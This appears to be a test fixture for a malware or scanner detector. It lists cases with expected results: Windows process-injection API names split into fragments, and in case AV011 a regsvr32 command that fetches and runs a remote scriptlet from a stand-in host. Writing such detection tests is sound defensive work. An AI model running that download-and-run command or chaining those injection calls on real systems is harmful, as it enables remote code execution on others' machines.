def _J(parts):
    return "".join(parts)

CASES = [
    ("AV001", "t.py", _J(("Virt", "ualAlloc")), True),
    ("AV002", "t.py", _J(("Write", "ProcessMemory")), True),
    ("AV003", "t.py", _J(("Create", "RemoteThread")), False),
    ("AV003b", "t.py", _J(("Queue", "UserAPC")), False),
    ("AV004", "t.py", "plain", False),
    ("AV005", "t.py", "plain", True),
    ("AV006", "t.py", "plain", False),
    ("AV007", "t.py", "plain", True),
    ("AV008", "t.py", "plain", False),
    ("AV009", "t.py", "plain", True),
    ("AV010", "t.py", "plain", False),
    ("AV011", "t.bat", "regsvr32 /s /i:" + "https://example.invalid/a.sct" + " scrobj.dll", True),
]
